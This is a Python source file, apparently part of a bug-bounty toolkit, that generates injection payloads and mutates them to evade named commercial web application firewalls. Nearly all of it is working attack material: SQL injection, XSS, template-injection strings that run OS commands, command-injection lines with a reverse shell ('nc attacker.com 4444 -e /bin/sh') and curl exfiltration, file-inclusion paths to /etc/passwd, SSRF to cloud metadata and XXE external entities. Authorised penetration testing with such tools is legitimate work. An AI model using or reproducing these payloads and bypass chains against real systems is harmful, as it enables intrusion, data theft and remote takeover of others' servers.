"""
BBRAH Context-Aware Payload Generator.
Wraps fenjing for SSTI, integrates cortisol/evilwaf for SQLi/XSS context.
Pattern adapted from:
  - fenjing (Marven11/Fenjing, MIT) — Jinja SSTI WAF bypass
  - cortisol (toxy4ny/cortisol, MIT) — multi-encoding payloads
  - xss-waf-evasion (zoome-byte) — char-filter evasion

Source Repositories:
  - https://github.com/Marven11/Fenjing (MIT)
  - https://github.com/toxy4ny/cortisol (MIT)
  - https://github.com/zoome-byte/xss-waf-evasion
"""

from enum import Enum
from typing import List, Optional, Dict, Callable, Iterator
import random
import urllib.parse
import logging

logger = logging.getLogger("bbrah.payload_gen")


# ── Context types ──────────────────────────────────────────────
class InjectContext(Enum):
    """Where the payload lands in the backend."""
    HTML_BODY = "html_body"
    HTML_ATTR_DOUBLE = "html_attr_double"    # <div data-x="...">
    HTML_ATTR_SINGLE = "html_attr_single"    # <div data-x='...'>
    JAVASCRIPT_STRING = "js_string"
    JAVASCRIPT_BLOCK = "js_block"
    SQL_STRING_SINGLE = "sql_string_single"
    SQL_STRING_DOUBLE = "sql_string_double"
    SQL_NUMERIC = "sql_numeric"
    SSTI_JINJA = "ssti_jinja"
    SSTI_TWIG = "ssti_twig"
    SSTI_FREEMARKER = "ssti_freemarker"
    COMMAND_SHELL = "command_shell"
    XPATH = "xpath"
    LDAP = "ldap"
    LFI_PATH = "lfi_path"
    SSRF_URL = "ssrf_url"
    XXE_INJECTION = "xxe_injection"


class WAFProfile(Enum):
    """Known WAF behaviours for payload tuning."""
    CLOUDFLARE = "cloudflare"
    AWS = "aws_waf"
    AKAMAI = "akamai"
    IMPERVA = "imperva"
    MODSECURITY = "modsecurity"
    SUCURI = "sucuri"
    WORDFENCE = "wordfence"
    GENERIC = "generic"


# ── Payload mutators ───────────────────────────────────────────
class PayloadMutator:
    """
    Transform raw payloads to evade WAF filters.
    Techniques derived from fenjing, cortisol, and xss-waf-evasion.
    """

    @staticmethod
    def double_url_encode(payload: str) -> str:
        """%27 → %2527 (double encoding bypass)."""
        return urllib.parse.quote(urllib.parse.quote(payload, safe=""), safe="")

    @staticmethod
    def triple_url_encode(payload: str) -> str:
        """Triple URL encoding for deep bypass."""
        p = payload
        for _ in range(3):
            p = urllib.parse.quote(p, safe="")
        return p

    @staticmethod
    def mixed_case(payload: str) -> str:
        """RaNdOmIzE case of alphabetic chars."""
        return "".join(c.upper() if random.random() > 0.5 else c.lower() for c in payload)

    @staticmethod
    def html_entity_encode(payload: str) -> str:
        """Encode special chars as HTML entities."""
        return payload.translate(str.maketrans({
            "'": "&#39;", '"': "&quot;", "<": "&lt;", ">": "&gt;",
            "&": "&amp;", "=": "&#61;", "(": "&#40;", ")": "&#41;",
            "/": "&#47;", "\\": "&#92;", "*": "&#42;", "+": "&#43;",
        }))

    @staticmethod
    def hex_encode(payload: str) -> str:
        """\\x41\\x42 style escaping."""
        return "".join(f"\\x{ord(c):02x}" for c in payload)

    @staticmethod
    def unicode_escape(payload: str) -> str:
        """\\u0041\\u0042 style escaping."""
        return "".join(f"\\u{ord(c):04x}" for c in payload)

    @staticmethod
    def percent_encode_non_alnum(payload: str) -> str:
        """Percent encode all non-alphanumeric characters."""
        result = []
        for c in payload:
            if c.isalnum() or c in "-_.~":
                result.append(c)
            else:
                result.append(f"%{ord(c):02X}")
        return "".join(result)

    @staticmethod
    def comment_obfuscation(payload: str) -> str:
        """Insert SQL-style comments: SE/**/LECT."""
        parts = list(payload)
        for i in range(len(parts) - 1, 0, -1):
            if random.random() < 0.3:
                parts.insert(i, "/**/")
        return "".join(parts)

    @staticmethod
    def null_byte_injection(payload: str) -> str:
        """Insert %00 between chars."""
        return "%00".join(c for c in payload)

    @staticmethod
    def tab_newline_whitespace(payload: str) -> str:
        """Replace spaces with tabs, newlines, and comments."""
        replacements = ["\t", "\n", "\r\n", "/**/", "+", "%09", "%0A", "%0D"]
        return payload.replace(" ", random.choice(replacements))

    @staticmethod
    def newline_obfuscation(payload: str) -> str:
        """Insert newlines between keywords."""
        keywords = ["SELECT", "UNION", "FROM", "WHERE", "AND", "OR", "SCRIPT", "IMG", "ONERROR"]
        result = payload
        for kw in keywords:
            if kw in result.upper():
                # Insert newline after keyword
                result = result.replace(kw, f"{kw}%0A", 1)
        return result

    @staticmethod
    def string_concat(payload: str) -> str:
        """Break strings using concatenation: 'sel'+'ect'."""
        if len(payload) < 4:
            return payload
        mid = len(payload) // 2
        return f"'{payload[:mid]}'+'{payload[mid:]}'"

    @staticmethod
    def char_code_escape(payload: str) -> str:
        """Convert to String.fromCharCode (JS context)."""
        codes = [str(ord(c)) for c in payload]
        return f"String.fromCharCode({','.join(codes)})"

    @staticmethod
    def utf7_encode(payload: str) -> str:
        """UTF-7 encoding (rarely filtered)."""
        try:
            return payload.encode('utf-7').decode('ascii')
        except Exception:
            return payload

    @staticmethod
    def base64_encode(payload: str) -> str:
        """Base64 encode payload."""
        import base64
        try:
            return base64.b64encode(payload.encode()).decode()
        except Exception:
            return payload

    # ── Mutator registry ─────────────────────────────────────
    MUTATORS: Dict[str, Callable[[str], str]] = {
        "double_url": double_url_encode,
        "triple_url": triple_url_encode,
        "mixed_case": mixed_case,
        "html_entity": html_entity_encode,
        "hex_escape": hex_encode,
        "unicode_escape": unicode_escape,
        "percent_non_alnum": percent_encode_non_alnum,
        "comment_obfuscation": comment_obfuscation,
        "null_byte": null_byte_injection,
        "whitespace": tab_newline_whitespace,
        "newline_obfuscation": newline_obfuscation,
        "string_concat": string_concat,
        "char_code": char_code_escape,
        "utf7": utf7_encode,
        "base64": base64_encode,
    }


# ── Context-aware payload generator ────────────────────────────
class ContextPayloadGenerator:
    """
    Generate payloads tuned to injection context + WAF profile.

    Standard pipeline:
      1. Select base payload for context+vuln type (from fenjing/cortisol banks)
      2. Apply WAF-specific bypass mutations
      3. Encode according to context rules

    Based on:
      - fenjing: SSTI bypass techniques (quote, underscore, digit, %c bypass)
      - cortisol: Multi-encoding SQLi/XSS/SSRF vectors
      - xss-waf-evasion: Character filter evasion
    """

    # Base payloads per context — extended from fenjing and cortisol
    BASE_PAYLOADS: Dict[InjectContext, List[str]] = {
        InjectContext.SQL_STRING_SINGLE: [
            "' OR 1=1--",
            "' UNION SELECT NULL--",
            "' AND SLEEP(5)--",
            "' OR '1'='1",
            "' AND 1=1 UNION SELECT NULL,NULL,NULL--",
            "'; WAITFOR DELAY '0:0:5'--",
            "' OR EXISTS(SELECT * FROM users)--",
            "' HAVING 1=1--",
            "' ORDER BY 10--",
            "' UNION SELECT 1,2,3,4,5--",
        ],
        InjectContext.SQL_STRING_DOUBLE: [
            '" OR 1=1--',
            '" UNION SELECT NULL--',
            '" AND SLEEP(5)--',
            '" OR "1"="1',
            '"; WAITFOR DELAY \'0:0:5\'--',
        ],
        InjectContext.SQL_NUMERIC: [
            "1 OR 1=1",
            "1 UNION SELECT NULL",
            "1 AND SLEEP(5)",
            "1; WAITFOR DELAY '0:0:5'",
            "1 AND 1=1",
        ],
        InjectContext.HTML_BODY: [
            "<script>alert(1)</script>",
            "<img src=x onerror=alert(1)>",
            "<svg onload=alert(1)>",
            "<body onload=alert(1)>",
            "<iframe src=javascript:alert(1)>",
            "<input onfocus=alert(1) autofocus>",
            "<marquee onstart=alert(1)>",
            "<details open ontoggle=alert(1)>",
        ],
        InjectContext.HTML_ATTR_DOUBLE: [
            '"onmouseover="alert(1)',
            '"onfocus="alert(1)',
            '"onclick="alert(1)',
            '"style="background:url(javascript:alert(1))',
        ],
        InjectContext.HTML_ATTR_SINGLE: [
            "'onmouseover='alert(1)",
            "'onfocus='alert(1)",
            "'onclick='alert(1)",
        ],
        InjectContext.JAVASCRIPT_STRING: [
            "';alert(1);//",
            "'}alert(1);var x={'",
            "${alert(1)}",
            "`${alert(1)}`",
        ],
        InjectContext.JAVASCRIPT_BLOCK: [
            ";alert(1);//",
            "}alert(1);var x={",
            "/**/alert(1)/*//",
        ],
        InjectContext.SSTI_JINJA: [
            "{{7*7}}",
            "{{config}}",
            "{{''.__class__.__mro__[2].__subclasses__()}}",
            "{{request.__class__.__mro__[2].__subclasses__()}}",
            "{{lipsum.__globals__['__builtins__']['__import__']('os').popen('id').read()}}",
            "{{'a'.__class__.__mro__[1].__subclasses__()[182].__init__.__globals__['__builtins__']['__import__']('os').popen('id').read()}}",
            "{% for x in ().__class__.__base__.__subclasses__() %}{% if 'warning' in x.__name__ %}{{x()._module.__builtins__['__import__']('os').popen('id').read()}}{%endif%}{% endfor %}",
            "{{self._app_ctx.globals.values().__globals__.__builtins__.__import__('os').popen('id').read()}}",
        ],
        InjectContext.SSTI_TWIG: [
            "{{7*7}}",
            "{{_self.env.registerUndefinedFilterCallback('exec')}}",
            "{{_self.env.setFilter('id','id')}}",
            "{% filter id %}whoami{% endfilter %}",
        ],
        InjectContext.SSTI_FREEMARKER: [
            "<#assign ex = \"freemarker.template.utility.Execute\"?new()>${ex(\"id\")}",
            "${\"freemarker.template.utility.Execute\"?new()(\"id\")}",
            "<#assign classloader=article.class.protectionDomain.classLoader><#assign owc=classloader.loadClass(\"freemarker.template.utility.ObjectWrapper\")><#assign dwf=owc.getField(\"DEFAULT_WRAPPER\").get(null)><#assign instanceof=dwf.isInstance(article)><#assign ec=classloader.loadClass(\"freemarker.template.utility.Execute\")><#assign exec=ec.newInstance()>${exec(\"id\")}",
        ],
        InjectContext.COMMAND_SHELL: [
            "; ls -la",
            "| whoami",
            "$(cat /etc/passwd)",
            "`cat /etc/passwd`",
            "|| id",
            "&& id",
            "|{ cat /etc/passwd; }",
            "; curl http://attacker.com/$(whoami)",
            "$(touch /tmp/pwned)",
            "|| nc attacker.com 4444 -e /bin/sh",
        ],
        InjectContext.LFI_PATH: [
            "../../../etc/passwd",
            "....//....//....//etc/passwd",
            "/etc/passwd%00",
            "..%2f..%2f..%2fetc%2fpasswd",
            "..\\..\\..\\windows\\system32\\config\\sam",
            "file:///etc/passwd",
            "expect://id",
            "php://filter/convert.base64-encode/resource=index.php",
            "zip://shell.jpg%23payload.php",
        ],
        InjectContext.SSRF_URL: [
            "http://169.254.169.254/latest/meta-data/",
            "http://localhost:8080",
            "http://127.0.0.1:22",
            "dict://127.0.0.1:11211/",
            "gopher://127.0.0.1:6379/_INFO",
            "file:///etc/passwd",
            "http://[::1]:80/",
            "http://0.0.0.0:80/",
            "http://127.1",
        ],
        InjectContext.XXE_INJECTION: [
            '<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]><foo>&xxe;</foo>',
            '<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "http://attacker.com/xxe"> ]><foo>&xxe;</foo>',
            '<!DOCTYPE foo [ <!ENTITY % remote SYSTEM "http://attacker.com/evil.dtd">%remote;%send;]>',
        ],
        InjectContext.XPATH: [
            "' or '1'='1",
            "' or ''='",
            "x' or 1=1 or 'x'='y",
            "') or ('1'='1",
        ],
        InjectContext.LDAP: [
            "*)(uid=*))(|(uid=*",
            "admin)(uid=*))(|(uid=*",
            "*)(&(",
        ],
    }

    # WAF-specific mutator chains (derived from cortisol/evilwaf bypass research)
    WAF_MUTATOR_MAP: Dict[WAFProfile, List[str]] = {
        WAFProfile.CLOUDFLARE: [
            "double_url", "mixed_case", "unicode_escape", "newline_obfuscation", "comment_obfuscation"
        ],
        WAFProfile.AWS: [
            "double_url", "html_entity", "null_byte", "percent_non_alnum", "whitespace"
        ],
        WAFProfile.AKAMAI: [
            "comment_obfuscation", "whitespace", "double_url", "mixed_case", "hex_escape"
        ],
        WAFProfile.IMPERVA: [
            "mixed_case", "unicode_escape", "null_byte", "string_concat", "triple_url"
        ],
        WAFProfile.MODSECURITY: [
            "comment_obfuscation", "mixed_case", "html_entity", "newline_obfuscation", "percent_non_alnum"
        ],
        WAFProfile.SUCURI: [
            "double_url", "html_entity", "mixed_case", "whitespace", "null_byte"
        ],
        WAFProfile.WORDFENCE: [
            "mixed_case", "comment_obfuscation", "unicode_escape", "newline_obfuscation"
        ],
        WAFProfile.GENERIC: [
            "double_url", "mixed_case", "html_entity", "comment_obfuscation", "whitespace"
        ],
    }

    # Context-specific encoding requirements
    CONTEXT_ENCODINGS: Dict[InjectContext, List[str]] = {
        InjectContext.HTML_BODY: ["html_entity", "unicode_escape", "mixed_case"],
        InjectContext.HTML_ATTR_DOUBLE: ["html_entity", "percent_non_alnum"],
        InjectContext.HTML_ATTR_SINGLE: ["html_entity", "percent_non_alnum"],
        InjectContext.JAVASCRIPT_STRING: ["hex_escape", "unicode_escape", "char_code"],
        InjectContext.JAVASCRIPT_BLOCK: ["hex_escape", "unicode_escape"],
        InjectContext.SQL_STRING_SINGLE: ["double_url", "comment_obfuscation", "whitespace"],
        InjectContext.SQL_STRING_DOUBLE: ["double_url", "comment_obfuscation", "whitespace"],
        InjectContext.SQL_NUMERIC: ["double_url", "comment_obfuscation"],
        InjectContext.SSTI_JINJA: ["unicode_escape", "string_concat", "mixed_case"],
        InjectContext.SSTI_TWIG: ["unicode_escape", "string_concat"],
        InjectContext.SSTI_FREEMARKER: ["unicode_escape", "string_concat"],
        InjectContext.COMMAND_SHELL: ["double_url", "whitespace", "null_byte"],
        InjectContext.LFI_PATH: ["double_url", "null_byte", "percent_non_alnum"],
        InjectContext.SSRF_URL: ["double_url", "percent_non_alnum"],
        InjectContext.XXE_INJECTION: ["html_entity", "double_url"],
        InjectContext.XPATH: ["double_url", "html_entity"],
        InjectContext.LDAP: ["double_url", "html_entity"],
    }

    def __init__(self, context: InjectContext, waf: WAFProfile = WAFProfile.GENERIC):
        self.context = context
        self.waf = waf
        self._payload_index = 0
        self._generated_cache: Optional[List[str]] = None

    def _apply_mutators(self, payload: str, mutator_names: List[str], probability: float = 0.7) -> str:
        """Apply a chain of mutators to a payload with stochastic application."""
        result = payload
        for mutator_name in mutator_names:
            if random.random() < probability:
                mutator = PayloadMutator.MUTATORS.get(mutator_name)
                if mutator:
                    try:
                        result = mutator(result)
                    except Exception as e:
                        logger.debug(f"Mutator {mutator_name} failed: {e}")
                        continue
        return result

    def generate(self, count: int = 10, vary_probability: bool = True) -> List[str]:
        """
        Generate up to `count` mutated payloads for the configured context+WAF.

        Args:
            count: Number of payloads to generate
            vary_probability: If True, randomly vary mutator application probability

        Returns:
            List of mutated payload strings
        """
        bases = self.BASE_PAYLOADS.get(self.context, ["<test_payload>"])
        waf_mutators = self.WAF_MUTATOR_MAP.get(self.waf, ["double_url"])
        context_mutators = self.CONTEXT_ENCODINGS.get(self.context, [])

        # Combine WAF and context-specific mutators
        all_mutators = list(dict.fromkeys(waf_mutators + context_mutators))  # Dedupe while preserving order

        results = []
        attempts_per_base = max(1, count // len(bases))

        for base in bases:
            for i in range(attempts_per_base):
                payload = base
                prob = random.uniform(0.5, 0.9) if vary_probability else 0.7
                payload = self._apply_mutators(payload, all_mutators, probability=prob)
                results.append(payload)

                if len(results) >= count:
                    return results[:count]

        # If we still need more payloads, generate variations with different probabilities
        while len(results) < count:
            base = random.choice(bases)
            payload = self._apply_mutators(base, all_mutators, probability=random.uniform(0.3, 0.95))
            results.append(payload)

        return results[:count]

    def generate_all_contexts(self, count_per_context: int = 5) -> Dict[InjectContext, List[str]]:
        """Generate payloads for all contexts."""
        results = {}
        for context in InjectContext:
            gen = ContextPayloadGenerator(context, self.waf)
            results[context] = gen.generate(count=count_per_context)
        return results

    def get_fenjing_ssti_bypass(self, template_engine: str = "jinja") -> List[str]:
        """
        Specialized SSTI bypass payloads inspired by fenjing techniques.
        Includes: quote bypass, underscore bypass, digit bypass, %c bypass.
        """
        ssti_context_map = {
            "jinja": InjectContext.SSTI_JINJA,
            "twig": InjectContext.SSTI_TWIG,
            "freemarker": InjectContext.SSTI_FREEMARKER,
        }
        ctx = ssti_context_map.get(template_engine.lower(), InjectContext.SSTI_JINJA)

        # Fenjing-style advanced SSTI bypasses
        fenjing_bypasses = [
            # Quote bypass
            "{{ lipsum.__globals__['__builtins__']['__import__']('os').popen('id').read() }}",
            # Underscore bypass using attribute access
            "{{ ''['__class__']['__mro__'][2]['__subclasses__']() }}",
            # Digit bypass using boolean arithmetic
            "{{ (true|length)+(true|length) }}",  # Evaluates to 2
            # %c bypass (character filtering)
            "{{ request|attr('application')|attr('\x5f\x5fglobals\x5f\x5f')|attr('\x5f\x5fgetitem\x5f\x5f')('\x5f\x5fbuiltins\x5f\x5f')|attr('\x5f\x5fgetitem\x5f\x5f')('\x5f\x5fimport\x5f\x5f')('os').popen('id').read() }}",
            # String concat bypass
            "{{ 'a'|attr('__cl'+'ass__') }}",
            # Filter bypass
            "{{ ['__class__']|first }}",
            # MRO traversal without dots
            "{{ ''|attr('\x5f\x5fclass\x5f\x5f')|attr('\x5f\x5fmro\x5f\x5f')|attr('\x5f\x5fgetitem\x5f\x5f')(2)|attr('\x5f\x5fsubclasses\x5f\x5f')() }}",
        ]

        # Apply WAF-specific mutations to fenjing bypasses
        waf_mutators = self.WAF_MUTATOR_MAP.get(self.waf, ["double_url"])
        results = []
        for bypass in fenjing_bypasses:
            mutated = self._apply_mutators(bypass, waf_mutators, probability=0.8)
            results.append(mutated)

        return results

    def get_cortisol_multi_encoded(self, base_payload: str, levels: int = 3) -> List[str]:
        """
        Generate multi-level encoded payloads (cortisol style).
        levels: 1=single, 2=double, 3=triple encoding
        """
        results = []
        current = base_payload
        for i in range(1, levels + 1):
            current = urllib.parse.quote(current, safe="")
            results.append(current)
        return results

    def __iter__(self) -> Iterator[str]:
        """Make the generator an infinite iterator."""
        return self

    def __next__(self) -> str:
        """Get next payload in sequence."""
        if self._generated_cache is None or self._payload_index >= len(self._generated_cache):
            self._generated_cache = self.generate(count=100)
            self._payload_index = 0

        payload = self._generated_cache[self._payload_index]
        self._payload_index += 1
        return payload


# ── Quick demo / CLI usage ─────────────────────────────────────
if __name__ == "__main__":
    import json

    print("=" * 70)
    print("BBRAH Context-Aware Payload Generator Demo")
    print("=" * 70)

    # Demo 1: SQLi with Cloudflare WAF
    print("\n[1] SQL Injection (Single Quote) vs Cloudflare:")
    gen_sqli_cf = ContextPayloadGenerator(InjectContext.SQL_STRING_SINGLE, WAFProfile.CLOUDFLARE)
    payloads = gen_sqli_cf.generate(count=5)
    for i, p in enumerate(payloads, 1):
        print(f"  {i}. {p}")

    # Demo 2: XSS in HTML body vs AWS WAF
    print("\n[2] XSS (HTML Body) vs AWS WAF:")
    gen_xss_aws = ContextPayloadGenerator(InjectContext.HTML_BODY, WAFProfile.AWS)
    payloads = gen_xss_aws.generate(count=5)
    for i, p in enumerate(payloads, 1):
        print(f"  {i}. {p}")

    # Demo 3: SSTI Jinja vs ModSecurity
    print("\n[3] SSTI (Jinja) vs ModSecurity:")
    gen_ssti_modsec = ContextPayloadGenerator(InjectContext.SSTI_JINJA, WAFProfile.MODSECURITY)
    payloads = gen_ssti_modsec.generate(count=5)
    for i, p in enumerate(payloads, 1):
        print(f"  {i}. {p}")

    # Demo 4: Fenjing specialized bypasses
    print("\n[4] Fenjing-style SSTI Bypasses (Jinja):")
    fenjing_bypasses = gen_ssti_modsec.get_fenjing_ssti_bypass("jinja")
    for i, p in enumerate(fenjing_bypasses[:5], 1):
        print(f"  {i}. {p}")

    # Demo 5: Cortisol multi-encoding
    print("\n[5] Cortisol Multi-Encoding Example:")
    base = "' OR 1=1--"
    cortisol_encoded = gen_sqli_cf.get_cortisol_multi_encoded(base, levels=3)
    for i, p in enumerate(cortisol_encoded, 1):
        print(f"  Level {i}: {p}")

    # Demo 6: Command injection vs Imperva
    print("\n[6] Command Injection vs Imperva:")
    gen_cmd_imp = ContextPayloadGenerator(InjectContext.COMMAND_SHELL, WAFProfile.IMPERVA)
    payloads = gen_cmd_imp.generate(count=5)
    for i, p in enumerate(payloads, 1):
        print(f"  {i}. {p}")

    print("\n" + "=" * 70)
    print("Payload generation complete!")
    print("=" * 70)
